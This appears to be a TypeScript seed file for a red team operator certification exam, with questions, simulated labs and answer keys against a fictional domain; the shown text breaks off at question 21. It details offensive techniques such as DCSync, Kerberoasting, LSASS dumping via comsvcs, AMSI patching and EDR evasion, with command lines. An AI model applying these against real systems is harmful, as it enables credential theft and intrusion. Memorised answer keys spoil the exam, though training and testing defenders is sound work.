import type { ExamSeed } from "./types";

/**
 * RED-301 — Elite Red Team Operator Certification (insane tier).
 * 64 MCQ + 12 multi-select + 14 hands-on scenarios + 10 in-console practical labs
 * = 100 questions, 1340 points, pass 70%. OSEP/CRTO-grade adversary operations:
 * AD & Kerberos abuse, C2 infrastructure, evasion, lateral movement, persistence,
 * Entra ID identity attacks, phishing infrastructure and operator OPSEC, all
 * against the synthetic corp.nordwind.test enterprise.
 */
export const EXAM_RED301: ExamSeed = {
  slug: "red-301",
  name: "Elite Red Team Operator Exam",
  cert: "RED Certified Elite Red Team Operator",
  level: "insane",
  brief:
    "Elite-level adversary operations: 100 questions spanning Active Directory attacks, Kerberos abuse, C2 infrastructure, evasion, lateral movement, persistence, cloud identity, phishing infrastructure and operator OPSEC. The exam mixes deep knowledge questions, hands-on artifact-analysis scenarios and ten in-console practical labs where you exploit simulated environments to capture flags. Treat it as a four-hour, full-chain OSEP/CRTO-grade assessment of tradecraft, not trivia.",
  durationMin: 240,
  passPct: 70,
  xp: 1800,
  questions: [
    // ---- Q1 dcsync replication rights ----
    {
      idx: 1,
      type: "mcq",
      domain: "Active Directory Attacks",
      points: 10,
      prompt:
        "Your compromised account is a plain Domain Users member, but an ACL review shows it holds exactly two extended rights on the domain naming context — the ACEs reference GUIDs 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2 and 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2. `lsadump::dcsync /user:krbtgt` succeeds from your box. Which rights made that possible?",
      options: [
        "SeBackupPrivilege and SeRestorePrivilege in the process token",
        "DS-Replication-Get-Changes and DS-Replication-Get-Changes-All — the replication extended rights on the domain NC",
        "GenericAll on the Infrastructure container plus the Replicate-Single-Object control",
        "Membership in Server Operators on a domain controller",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "DCSync is just the DRsuapi GetNCChanges replication call; any principal holding DS-Replication-Get-Changes (1131f6aa…) plus DS-Replication-Get-Changes-All (1131f6ad…) on the domain partition can request any object's secret material, including krbtgt's hash. Domain Admins and DC machine accounts hold these by default, which is why delegated service accounts with them are prime ACL-abuse targets. Backup privileges are a different path (reg save / robocopy-style), and Server Operators never grants directory replication.",
      },
    },
    // ---- Q2 golden ticket detection ----
    {
      idx: 2,
      type: "mcq",
      domain: "Kerberos Abuse",
      points: 10,
      prompt:
        "A defender asks which log relationship betrays golden-ticket use in a domain where all DCs forward Windows security events. Given that the forged TGT is used, never requested, what is the highest-fidelity signal?",
      options: [
        "4624 type-3 logons (and 4769 service-ticket use) for a user with no corresponding 4768 TGT issuance from any DC",
        "TGTs larger than the UDP datagram limit force TCP, which the DC logs as warning 0xC0000095",
        "4769 events where Ticket Encryption Type is 0x12 (AES-256)",
        "A spike in 4771 Kerberos pre-authentication failures",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A golden ticket is minted offline with the krbtgt key, so no 4768 'TGT granted' event ever exists — but every use of that ticket still produces logon (4624) and TGS (4769) events. Hunting for authentication activity lacking a matching TGT issuance is the classic detection. Etype 0x12 in 4769 is a normal AES artifact, and pre-auth failures point at guessing, not forgery.",
      },
    },
    // ---- Q3 sharphound sources (multi) ----
    {
      idx: 3,
      type: "multi",
      domain: "Active Directory Attacks",
      points: 10,
      prompt:
        "SharpHound runs `--CollectionMethod All` from one domain-joined workstation as a standard user in corp.nordwind.test. Which data sources actually feed the resulting graph? (choose 3)",
      options: [
        "LDAP queries against a domain controller for users, groups, computers, trusts, GPO links and ACLs",
        "Remote SAMR enumeration of local group memberships on reachable collection targets",
        "LSASS memory dumps to harvest plaintext credentials from logged-on users",
        "Logged-on session enumeration (NetSessionEnum and remote registry) that links users to the systems they touch",
        "AXFR zone transfers from every domain controller's DNS service",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "SharpHound merges directory data pulled over LDAP (readable by any authenticated user by design), local-group collection via remote SAMR, and session/local-admin correlation via NetSessionEnum/remote registry into its graph. It never touches LSASS — that is credential theft, not collection — and AD-integrated DNS does not permit unauthenticated zone transfers for mapping attack paths.",
      },
    },
    // ---- Q4 jitter math ----
    {
      idx: 4,
      type: "mcq",
      domain: "Red Team OPSEC",
      points: 10,
      prompt:
        "Your implant is configured for a 60-second sleep with 30% jitter. The SOC's proxy analyst starts reviewing inter-callback gaps. Which observation is inside the configured range and therefore unremarkable on its own?",
      options: [
        "A single 39-second gap",
        "A single 61-second gap",
        "A single 85-second gap",
        "A run of 200 gaps, each exactly 60.00 seconds",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "30% jitter on a 60-second sleep randomizes each interval within 60 ± 18 s, i.e. 42–78 s — a 61-second gap is squarely ordinary. 39 s and 85 s fall outside the band (39 s could pass as network jitter in isolation but is not in the configured range), while 200 identical 60.00 s intervals show zero jitter: perfect periodicity is the textbook beacon signature even when every value is individually plausible.",
      },
    },
    // ---- Q5 practical: bloodhound path ----
    {
      idx: 5,
      type: "practical",
      domain: "Active Directory Attacks",
      points: 30,
      prompt: "Practical lab — Active Directory attack-path analysis on a simulated engagement console.",
      practical: {
        brief:
          "Post-phish, you control k.weise, an IT helpdesk user in corp.nordwind.test. The ops jump box has graph tooling staged and a previous collection cached. Your lead wants the shortest privilege path from the foothold to Domain Admins before the change window opens.",
        task:
          "Use the staged collection and the path-report tool to resolve the shortest path from k.weise to the Domain Admins group, and recover the verification token the tool emits for that path.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-01",
          user: "operator",
          os: "Ubuntu 22.04 LTS (engagement jump box)",
          motd: "EV-114 ops console — corp.nordwind.test (simulated)",
          files: {
            "/home/operator/README.txt":
              "EV-114 — post-phish console.\n" +
              "Foothold: k.weise (IT-Helpdesk, standard user).\n" +
              "Objective: shortest attack path k.weise -> Domain Admins.\n" +
              "Graph data: run SharpHound (collection is cached for the\n" +
              "query tool). The path-report tool prints a verification token\n" +
              "for the resolved path — that token is your flag.",
            "/home/operator/notes/tools.md":
              "SharpHound [options]  — (re)collect AD graph data\n" +
              "bh-query --start <user> --end <group>  — resolve shortest path\n" +
              "(cached collection is used automatically by bh-query)",
            "/home/operator/.bash_history":
              "SharpHound --CollectionMethod All --Domain corp.nordwind.test\n" +
              "bh-query --start k.weise --end 'DOMAIN ADMINS@CORP.NORDWIND.TEST'",
            "/home/operator/loot/users.json":
              "[\n" +
              '  {"name": "k.weise", "dept": "IT-Helpdesk", "adminCount": false, "spn": null},\n' +
              '  {"name": "m.reyes", "dept": "IT-Helpdesk", "adminCount": false, "spn": null},\n' +
              '  {"name": "svc_backup", "dept": "Infrastructure", "adminCount": false, "spn": "backup/fs01.corp.nordwind.test"},\n' +
              '  {"name": "svc_deploy", "dept": "Infrastructure", "adminCount": true, "spn": "HOST/srv-app04.corp.nordwind.test"}\n' +
              "]",
            "/home/operator/loot/groups.json":
              "[\n" +
              '  {"group": "IT-Helpdesk", "members": ["k.weise", "m.reyes"],\n' +
              '   "acls": [{"target": "SERVER-ADMINS", "right": "GenericAll"}]},\n' +
              '  {"group": "SERVER-ADMINS", "members": ["svc_deploy"], "memberOf": ["DOMAIN ADMINS"], "acls": []},\n' +
              '  {"group": "DOMAIN ADMINS", "members": ["administrator"], "acls": []}\n' +
              "]",
            "/home/operator/loot/domains.json":
              '  {"domain": "corp.nordwind.test", "netbios": "CORP",\n' +
              '   "functionalLevel": "2016",\n' +
              '   "domainSid": "S-1-5-21-3770648738-2204324821-3291152859"}',
          },
          commands: {
            SharpHound:
              "SharpHound 2.4.0.0\n" +
              "[+] Enumerating domain: CORP.NORDWIND.TEST (10.20.0.10)\n" +
              "[+] Cache seeded with 412 objects / 611 relationships\n" +
              "[+] Collection complete — data available to bh-query",
            "bh-query":
              "resolving shortest path: k.weise -> DOMAIN ADMINS@CORP.NORDWIND.TEST\n" +
              "\n" +
              "  1. k.weise        --MemberOf-->  IT-Helpdesk\n" +
              "  2. IT-Helpdesk    --GenericAll--> SERVER-ADMINS   (full control of the group object)\n" +
              "  3. attacker-added member --MemberOf--> DOMAIN ADMINS\n" +
              "\n" +
              "path length: 3 · verified against cached collection\n" +
              "GenericAll on SERVER-ADMINS lets IT-Helpdesk write their own member in.\n" +
              "verification token: rtd{genericall_path_to_da}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{genericall_path_to_da}"],
        explain:
          "The cached collection (visible in loot/groups.json) shows IT-Helpdesk holds GenericAll over SERVER-ADMINS, a group nested into Domain Admins. Running the path-report tool (`bh-query`, invoked exactly as the .bash_history and tools.md suggest) prints the three-hop path and its verification token: rtd{genericall_path_to_da}. This is the classic BloodHound story: a helpdesk group with full control of a privileged group converts straight into Domain Admin.",
      },
    },
    // ---- Q6 lsass dump path ----
    {
      idx: 6,
      type: "mcq",
      domain: "Evasion & AV Bypass",
      points: 10,
      prompt:
        "On a Windows host where mimikatz.exe is IOC'd at the perimeter, powershell.exe script-block logging is on, and you need an LSASS minidump before the operator's window closes. Which technique has the smallest pre-existing signature footprint while still producing the dump?",
      options: [
        "procdump.exe -ma lsass.exe with default arguments",
        "rundll32.exe comsvcs.dll, MiniDump <lsass_pid> dump.bin full — using the signed OS library to write the dump",
        "Task Manager's 'Create dump file' action from the Details tab",
        "PowerSploit Out-Minidump from a powershell.exe session",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "comsvcs.dll!MiniDump is a signed, LOLBin-style route: no attacker binary touches disk, rundll32 is ubiquitous, and the dump is written by a Windows component — historically no default rule fired on it. Procdump and Out-Minidump are heavily signatured, and Task Manager requires an interactive desktop session you rarely have on a server. Note the residual telemetry: any LSASS handle-open can still be caught by Sysmon EID 10 or kernel-callback EDRs — the LOLBin only dodges static signatures.",
      },
    },
    // ---- Q7 rc4 etype truths (multi) ----
    {
      idx: 7,
      type: "multi",
      domain: "Kerberos Abuse",
      points: 10,
      prompt:
        "During a Kerberoasting sweep against corp.nordwind.test you capture several TGS-REPs. Which statements about RC4-HMAC (etype 0x17) service tickets are correct? (choose 3)",
      options: [
        "The TGS-REP key material is derived from the service account's NT hash, so hashcat -m 13100 can attack it offline",
        "RC4 service tickets are encrypted under the krbtgt AES-256 key, so only a DCSync can recover them",
        "A burst of 4769 events with Ticket Encryption Type 0x17 from one account is the classic Kerberoasting detection pattern",
        "AES-256 (0x12) tickets crack just as quickly because both etypes export to the same hashcat format",
        "The KDC will still honor a client-requested RC4 downgrade while the service account registers RC4 keys — which is why Rubeus exposes an explicit RC4 option",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "RC4-HMAC keys are the NT hash, making 0x17 tickets offline-crackable with mode 13100; AES tickets use keys derived through string-to-key (PBKDF2), which is dramatically slower to attack. 4769 with etype 0x17 from a single user is the textbook Kerberoasting hunt. And the downgrade is real: etype negotiation lets a client ask for RC4 when the account still supports it — hence explicit RC4 flags in tooling and the 'AES-only accounts' hardening advice.",
      },
    },
    // ---- Q8 initial access container ----
    {
      idx: 8,
      type: "mcq",
      domain: "Phishing Infrastructure",
      points: 10,
      prompt:
        "The target's email gateway blocks: external macro documents, password-protected archives on detonation, double extensions, and .exe/.bat/.vbs attachments. Which initial-access package design most reliably reaches a Windows 10 endpoint with your staging logic intact?",
      options: [
        "An invoice.pdf.exe renamed after delivery with the icon swapped to Adobe's",
        "An ISO container holding a LNK whose target fetches the staged payload from your infrastructure when opened",
        "A macro-enabled .docm with an AutoOpen that drops the loader to %APPDATA%",
        "A password-protected ZIP containing build.exe with the password in the email body",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Mounting an ISO does not propagate the Mark-of-the-Web (Zone.Identifier ADS) to the files inside, so the LNK runs without the unblock prompt — and a LNK pointing at a staged loader keeps delivery code minimal and rotatable. The .docm is blocked at the gateway by policy, the ZIP+exe detonates in the sandbox, and double extensions have been default-flagged for a decade. The staged design also lets you re-tool without re-sending mail.",
      },
    },
    // ---- Q9 scenario: unconstrained delegation ----
    {
      idx: 9,
      type: "scenario",
      domain: "Active Directory Attacks",
      points: 20,
      prompt: "HANDS-ON — Read the delegation recon and pick the correct exploitation chain.",
      scenario: {
        brief:
          "During recon of corp.nordwind.test you enumerated delegation from a domain-user context. The DC's print spooler is confirmed RUNNING, and APP03 is the DC's nightly backup target over CIFS. Rubeus is already staged on APP03, where you have SYSTEM.",
        artifacts: [
          {
            name: "findDelegation.py output",
            body:
              "Impacket v0.11.0 - Copyright 2023 Fortra\n" +
              "\n" +
              "[*] Getting Kerberos delegated info for domain: CORP.NORDWIND.TEST\n" +
              "UserName  DelegationFlags              DelegationType\n" +
              "--------  ---------------------------  --------------\n" +
              "APP03$    TRUSTED_FOR_DELEGATION       Unconstrained",
          },
          {
            name: "engagement notes",
            body:
              "DC01 spooler service: RUNNING (RpcRemoteFindFirstPrinterFree... OK via MS-RPRN probe)\n" +
              "Nightly backup: DC01 pushes CIFS data to APP03 (Z: share)\n" +
              "Operator position: SYSTEM on APP03, Rubeus staged in C:\\Temp",
          },
        ],
        task: "Given these artifacts, which chain converts your position into domain compromise with the fewest steps?",
        format: "Pick one option.",
      },
      options: [
        "AS-REP roast the APP03$ machine account, crack the machine password offline, then DCSync",
        "Coerce DC01 into authenticating to APP03 (PrinterBug), capture the delegated TGT cached in APP03's LSASS with Rubeus, then pass it to act as DC01$ and DCSync the krbtgt hash",
        "Request an S4U2Proxy ticket for cifs/DC01 as APP03$ and read the backup share contents",
        "Forge a silver ticket for cifs/APP03 with the machine account hash and steal the backup job output",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Unconstrained delegation caches any authenticating client's TGT in LSASS — and a coerced DC01$ ticket is a domain-admin-class credential. The chain is coercion (MS-RPRN, since the spooler runs) → Rubeus monitor/capture on APP03 → pass-the-ticket as the DC machine account → DCSync. The S4U paths are constrained-delegation primitives that don't apply here, and machine accounts require pre-auth, so AS-REP roasting is a non-starter.",
      },
    },
    // ---- Q10 spray telemetry ----
    {
      idx: 10,
      type: "mcq",
      domain: "Red Team OPSEC",
      points: 10,
      prompt:
        "Your password spray against corp.nordwind.test produces 14 authentication failures against a single DC in 90 seconds, all from one source IP. The client runs a tuned SIEM. What is the OPSEC problem?",
      options: [
        "Each failure is a 4625/4771 event and the burst maps one-to-one onto a textbook password-spray detection rule — you generated your own high-fidelity IOC",
        "The DC will lock out every sprayed account within minutes, alerting the helpdesk",
        "Kerberos pre-authentication makes failed attempts invisible in the security log",
        "Nothing — failed logons are routine user behavior at this rate and blend in",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Defenders detect behavior, not 'hacking': a dense cluster of failures from one source is one of the cheapest, highest-precision detections a SOC can deploy. Spray tooling spaces attempts and rotates sources precisely to stay under lockout and rate thresholds — the lockout worry is real but secondary, and the claim that failures are invisible is flatly wrong (4771/4625 exist for exactly this).",
      },
    },
    // ---- Q11 wmi execution ----
    {
      idx: 11,
      type: "mcq",
      domain: "Lateral Movement",
      points: 10,
      prompt:
        "You need remote command execution on APP02 with local-admin credentials. The host runs full Sysmon with service and task monitoring. Which execution channel creates neither a service, a scheduled task, nor a new on-disk executable on the target?",
      options: [
        "PsExec-style execution (service install, named-pipe command channel)",
        "impacket wmiexec.py — Win32_Process::Create over DCOM/RPC",
        "impacket atexec.py — remote task-scheduler execution",
        "smbexec.py — service-based semi-interactive shell",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "wmiexec pushes commands through the WMI provider host: no PSEXESVC service install (7045), no task creation (4698), and no dropped binary — the cleanest default telemetry of the four. atexec writes a scheduled task, and both psexec and smbexec create/start services. WMI still leaves traces (WMI-Activity operational logs, command-line auditing, 4648 logons), so 'quietest' is not 'silent'.",
      },
    },
    // ---- Q12 engagement cleanup ----
    {
      idx: 12,
      type: "mcq",
      domain: "Persistence & Trust Abuse",
      points: 10,
      prompt:
        "EV-114 wraps up on Friday. Which cleanup set is correct for the client handover, per standard red-team engagement practice?",
      options: [
        "Wipe every client-side Windows event log that references your activity so IR cannot reconstruct the intrusion",
        "Remove implants, scheduled tasks and accounts you created, restore modified GPOs/registry/configs, hand over a full artifact inventory, then run a joint debrief with the SOC",
        "Power down your C2 infrastructure and let the client's remediation team find and remove your persistence themselves",
        "Leave one implant active for the 30-day 'warranty window' promised in the SOW",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Cleanup = your artifacts out (implants, persistence, planted accounts, dropped tools, config changes), restoration of anything you altered, a complete inventory the SOC can hunt on, and a joint debrief. Erasing the client's own telemetry is evidence destruction — the opposite of an authorized engagement's purpose — and 'remediation will find it' or a leftover implant is a contract and trust failure.",
      },
    },
    // ---- Q13 redirector tier (multi) ----
    {
      idx: 13,
      type: "multi",
      domain: "C2 Infrastructure",
      points: 10,
      prompt:
        "Your team server must never receive a direct connection from the client estate. Which statements correctly justify the redirector tier in front of it? (choose 3)",
      options: [
        "Redirectors terminate and re-originate TLS, so the team server's certificate and real IP are never exposed to the target network",
        "A burned redirector can be replaced (DNS repoint or CDN origin change) without touching a single deployed implant",
        "Redirectors add a second layer of payload encryption that the team server cannot provide itself",
        "URI, header and fingerprint filtering at the redirector means probes and non-matching callbacks never reach the team server",
        "Routing through a redirector makes beacon traffic invisible to endpoint telemetry",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "Indirection is the point: TLS re-origination hides the backend identity, swapping infrastructure without re-deploying keeps sessions alive through a burn, and edge filtering absorbs researcher probes. Redirectors do not add encryption the implant doesn't already have, and endpoint telemetry on the victim host is completely unaffected by network topology.",
      },
    },
    // ---- Q14 amsi scanbuffer patch ----
    {
      idx: 14,
      type: "mcq",
      domain: "Evasion & AV Bypass",
      points: 10,
      prompt:
        "You patch the first bytes of amsi.dll!AmsiScanBuffer in your process with `mov eax, 0x80070057; ret`. What is the effect on subsequent AMSI-scanned content in that process?",
      options: [
        "Scanned buffers are encrypted in place before the EDR's filter driver sees them",
        "Every call returns E_INVALIDARG immediately and callers treat content as clean — malicious script and assembly content is never actually inspected",
        "AMSI is redirected to a decoy provider that returns benign results to a logging channel",
        "All ETW providers in the process are detached, blinding the agent to everything",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "0x80070057 is E_INVALIDARG: PowerShell and the .NET assembly loaders interpret the failed scan as 'no AMSI verdict available' and proceed — content is never inspected. It is a process-local, in-memory change (no persistence, no disk signature), which is why it pairs with reflection-loaded tooling. It does nothing to ETW, which must be handled separately (e.g., EtwEventWrite patching), and the patch must be re-applied per process.",
      },
    },
    // ---- Q15 practical: kerberoast ----
    {
      idx: 15,
      type: "practical",
      domain: "Kerberos Abuse",
      points: 30,
      prompt: "Practical lab — Kerberoasting chain from a foothold to a service account's loot share.",
      practical: {
        brief:
          "You hold phished credentials for k.weise in corp.nordwind.test and an ops box with impacket staged. Standard play: request service tickets for SPN accounts, crack the weak one offline, and loot the service account's file server. The DC is 10.20.0.10.",
        task:
          "Kerberoast the domain, recover the vulnerable service account's plaintext password, then open its loot share on the backup file server and capture the engagement marker.",
        format: "rtd{snake_case_words}",
        env: {
          host: "kali-op",
          user: "op",
          os: "Kali 2024.1 (impacket tooling staged)",
          motd: "EV-114 kerberoast console — corp.nordwind.test (simulated)",
          files: {
            "/home/op/notes/engagement.md":
              "Foothold: k.weise (phish, creds in /home/op/creds).\n" +
              "Domain: CORP.NORDWIND.TEST · DC: 10.20.0.10\n" +
              "Plan: request TGS for SPN accounts (GetUserSPNs.py), crack\n" +
              "the RC4 ticket offline (hashcat -m 13100 + rockyou), then loot\n" +
              "the service account's share on fs01 (10.20.0.41). svc accounts\n" +
              "administer fs01 — the cracked password opens a loot shell:\n" +
              "  ssh svc_backup@fs01",
            "/home/op/creds/kweise.txt":
              "k.weise : Tr0ub4dor&3Spring\n" +
              "(domain CORP.NORDWIND.TEST, dc-ip 10.20.0.10)",
            "/home/op/notes/targets.txt":
              "10.20.0.10   dc01.corp.nordwind.test   (DC)\n" +
              "10.20.0.41   fs01.corp.nordwind.test   (backup file server, svc_backup admin)",
            "/home/op/.bash_history":
              "GetUserSPNs.py -request -dc-ip 10.20.0.10 'corp.nordwind.test/k.weise:Tr0ub4dor&3Spring'\n" +
              "hashcat -m 13100 svc.hash /opt/wordlists/rockyou.txt",
            "/opt/wordlists/README.txt":
              "rockyou.txt (14,344,391 candidates) staged locally for offline cracking.\n" +
              "Kerberos TGS-REP (RC4) = hashcat mode 13100; AS-REP = 18200.",
          },
          commands: {
            "GetUserSPNs.py":
              "Impacket v0.11.0 - Copyright 2023 Fortra\n" +
              "\n" +
              "Password:\n" +
              "[*] ServicePrincipalName: MSSQLSvc/sql01.corp.nordwind.test:1433 — svc_sqlsvc (AES-only, skipped)\n" +
              "[*] ServicePrincipalName: backup/fs01.corp.nordwind.test — svc_backup (RC4 available)\n" +
              "[*] Requesting TGS for backup/fs01.corp.nordwind.test ...\n" +
              "$krb5tgs$23$*svc_backup$CORP.NORDWIND.TEST$backup/fs01.corp.nordwind.test*$7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d$e3f2a1b0c9d8e7f6...c41d\n" +
              "(etype 23 = RC4-HMAC — key material is the NT hash: crackable offline)",
            hashcat:
              "hashcat (v6.2.6) starting in dictionary mode\n" +
              "Dictionary..: /opt/wordlists/rockyou.txt\n" +
              "Recovered...: 1/1 (100.00%) Digests\n" +
              "\n" +
              "svc_backup:Blu3Gr@vyard!2023\n" +
              "\n" +
              "Session completed — password for the backup service account recovered.",
          },
          systems: [
            {
              host: "fs01",
              user: "svc_backup",
              os: "Ubuntu 22.04 (backup file server)",
              motd: "fs01 — CORP.NORDWIND.TEST backup file server (simulated)",
              files: {
                "/home/svc_backup/README.txt":
                  "Operator loot share (EV-114). Engagement material lives under /srv/backup/ops.",
                "/home/svc_backup/backup.log":
                  "03-11 02:00 rsync dc01:/srv/dcdump -> /srv/backup/dc01 OK\n" +
                  "03-11 02:41 rsync srv-app04:/data -> /srv/backup/app04 OK",
                "/srv/backup/README.txt":
                  "Nightly backup pool. Operator loot kept in ops/ — access granted to\n" +
                  "operators presenting the svc_backup credential.",
                "/srv/backup/ops/loot.txt":
                  "EV-114 kerberoast chain verified end-to-end.\n" +
                  "engagement marker: rtd{kerberoast_to_backup_share}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{kerberoast_to_backup_share}"],
        explain:
          "The chain: GetUserSPNs.py -request collects a TGS-REP for svc_backup's SPN (backup/fs01.corp.nordwind.test); etype 23 means the ticket is encrypted under the NT hash, so hashcat -m 13100 with rockyou recovers `Blu3Gr@vyard!2023`. With the service account's password you open its loot shell on fs01 (`ssh svc_backup@fs01`, as the engagement notes direct) and read the marker under /srv/backup/ops: rtd{kerberoast_to_backup_share}. The AES-only svc_sqlsvc ticket was deliberately skipped — AES keys are derived via string-to-key and are not worth the GPU time.",
      },
    },
    // ---- Q16 prt value ----
    {
      idx: 16,
      type: "mcq",
      domain: "Cloud & Entra ID",
      points: 10,
      prompt:
        "You extract a Primary Refresh Token and the accompanying device key material from a compromised hybrid-joined laptop. What does possession of a valid PRT actually grant?",
      options: [
        "Offline decryption of the on-prem NTDS.dit database",
        "Seamless SSO — minting session cookies and access tokens for Entra ID-connected cloud apps as that user, without a new interactive logon or MFA prompt, until the session is revoked",
        "The right to reset the user's on-prem AD password without knowing the current one",
        "A Kerberos TGT usable on any domain-joined host in the forest",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The PRT is the device-bound SSO credential for Entra ID: tooling like roadtx combines it with the device certificate/transport key to mint browser session cookies and Graph tokens as the user. It is not a Kerberos TGT (on-prem is a separate trust path via the SSO computer account), it cannot read NTDS.dit, and it changes nothing about password reset rights. The defensive counter is revoking refresh tokens/device compliance state, not password rotation alone.",
      },
    },
    // ---- Q17 user-mode evasion (multi) ----
    {
      idx: 17,
      type: "multi",
      domain: "Evasion & AV Bypass",
      points: 10,
      prompt:
        "The client's standard build runs a signature-heavy EDR that relies on user-mode ntdll inline hooks and on-disk scanning. Which techniques materially reduce exposure to that specific agent? (choose 3)",
      options: [
        "Execute post-exploitation tooling fully in memory (e.g., reflective .NET assembly loading) so on-disk AV never sees the binary",
        "Resolve APIs at runtime and invoke them through direct syscalls, skipping the hooked ntdll stubs",
        "Rename mimikatz.exe to chrome_update.exe before transferring it",
        "Map a pristine copy of ntdll.dll from disk and execute through its syscall stubs, replacing the hooked view",
        "Run your tool from a remote UNC path so the local agent never inspects it",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "In-memory execution removes the on-disk scan surface entirely; direct syscalls and clean-ntdll mapping both bypass user-mode inline hooks without the agent's interposition. A rename defeats nothing (hash and behavior are unchanged), and remote execution does not save you — the process image and its hooks still apply on access. Kernel-callback and ETW telemetry are a separate battle that none of this addresses by itself.",
      },
    },
    // ---- Q18 deconfliction channel ----
    {
      idx: 18,
      type: "mcq",
      domain: "Engagement Execution",
      points: 10,
      prompt:
        "The SOW staffs a joint deconfliction bridge with the client SOC during engagement hours. Mid-engagement, IR escalates 'possible ransomware precursor behavior' on a host you are NOT on. What is the bridge actually for?",
      options: [
        "Letting the red team claim or exclude activity in near-real time so IR doesn't chase your tradecraft — and so you don't collide with a real adversary on their network",
        "Taking tasking from IR commanders: the red team becomes surge support for containment",
        "Negotiating scope expansions verbally when new attack paths are found",
        "Handing your harvested client credentials to the SOC so they can rotate them centrally",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Deconfliction is a two-way attribution filter: when the SOC sees activity, you either own it ('ours, host X, standing by') or exclude it ('not us — treat as real'). That prevents both wasted IR effort on your telemetry and your tradecraft being torn out mid-chain. It is not a command relationship, scope changes belong in writing with the client POC, and credential handling follows the evidence-handling rules in the ROE, not an ad-hoc handover.",
      },
    },
    // ---- Q19 scenario: opth key choice ----
    {
      idx: 19,
      type: "scenario",
      domain: "Kerberos Abuse",
      points: 20,
      prompt: "HANDS-ON — Pick the correct key material for a native-looking overpass-the-hash.",
      scenario: {
        brief:
          "You hold an LSASS key excerpt for svc_deploy and need a TGT to drive wmiexec.py against a Kerberos-only segment. The domain's msDS-SupportedEncryptionTypes is set to AES-256/AES-128 only. You want the DC logs to look as native as possible.",
        artifacts: [
          {
            name: "mimikatz sekurlsa excerpt",
            body:
              "  Username : svc_deploy\n" +
              "  Domain   : CORP\n" +
              "  * LM         : (null)\n" +
              "  * NTLM       : 1f2c9d8e7b6a5c4d3e2f1a0b9c8d7e6f\n" +
              "  * AES256 key : 9c7d8e9f0a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5 (aes256_hmac)\n" +
              "  * AES128 key : 4e1f2a3b4c5d6e7f8091a2b3c4d5e6f7 (aes128_hmac)",
          },
          {
            name: "domain encryption policy",
            body:
              "msDS-SupportedEncryptionTypes (domain default): AES256-CTS-HMAC-SHA1-96, AES128-CTS-HMAC-SHA1-96\n" +
              "RC4-HMAC disabled for new ticket issuance. SIEM alerts on any 4768/4769 with etype 0x17.",
          },
        ],
        task: "Which key material do you feed the TGT request, and why?",
        format: "Pick one option.",
      },
      options: [
        "The NTLM hash — RC4 tickets are smaller and legacy traffic is typically ignored by SIEMs",
        "The AES256 key — Rubeus /asktgt with /aes256 yields an etype 0x12 ticket matching the domain default, producing no RC4 anomaly",
        "The AES128 key — shorter key material computes faster and looks equally native",
        "All three keys — Rubeus averages the etypes across the request",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Overpass-the-hash means requesting a real TGT using a stolen key as the shared secret. Presenting the AES256 key produces an etype 0x12 ticket — exactly what the domain's native clients request — while the NT hash would force an RC4 (0x17) ticket that both the policy and the SIEM rule single out. This is the OPSEC-correct upgrade from classic PtH in AES domains.",
      },
    },
    // ---- Q20 gmsa password readers ----
    {
      idx: 20,
      type: "mcq",
      domain: "Active Directory Attacks",
      points: 10,
      prompt:
        "corp.nordwind.test runs gMSA service accounts. Which principal set can actually retrieve a gMSA's 256-byte managed password (the value computed against the KDS root key)?",
      options: [
        "Only principals listed in the account's msDS-GroupMSAMembership (plus domain admins) — they can read msDS-ManagedPassword and derive the password with the KDS root key material",
        "Any authenticated user with a valid TGT — managed passwords replicate to every DC's SYSVOL",
        "Only Domain Admins; the password never leaves the KDS service",
        "Any local administrator on any domain host, regardless of directory read rights",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "gMSADumper and equivalent tooling read the msDS-ManagedPassword attribute, which the DACL restricts to principals named in msDS-GroupMSAMembership — that's why over-broad membership (e.g., 'Domain Computers') is a finding. The password never touches SYSVOL, and local admin rights on a random host grant nothing unless that host's computer object is in the allowed group.",
      },
    },
    // ---- Q21 allow-listed cname egress ----
    {
      idx: 21,
      type: "mcq",
      domain: "C2 Infrastructure",
      points: 10,
      prompt:
        "The client proxy allow-lists their marketing CDN's IP space (*.cdn-nordwind-partner.net). Your C2 front, cdn-metrics.nordwind-cdn.test, CNAMEs into that same CDN with a valid certificate for your hostname, and your beacon's SNI and Host both use your domain. Why does this structurally survive the allow-list?",
      options: [
        "Connections terminate on the already-permitted CDN edge with a matching SNI/Host pair — the proxy sees TLS to sanctioned infrastructure, and blocking your specific hostname would require per-CNAME deny logic the allow-list model was never built for",
        "The proxy cannot resolve .test domains and silently falls back to direct egress",
        "The CDN re-encrypts your beacon traffic with keys the proxy trusts, so inspection passes",
        "CDN compression shrinks beacon responses below the proxy's size threshold for logging",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
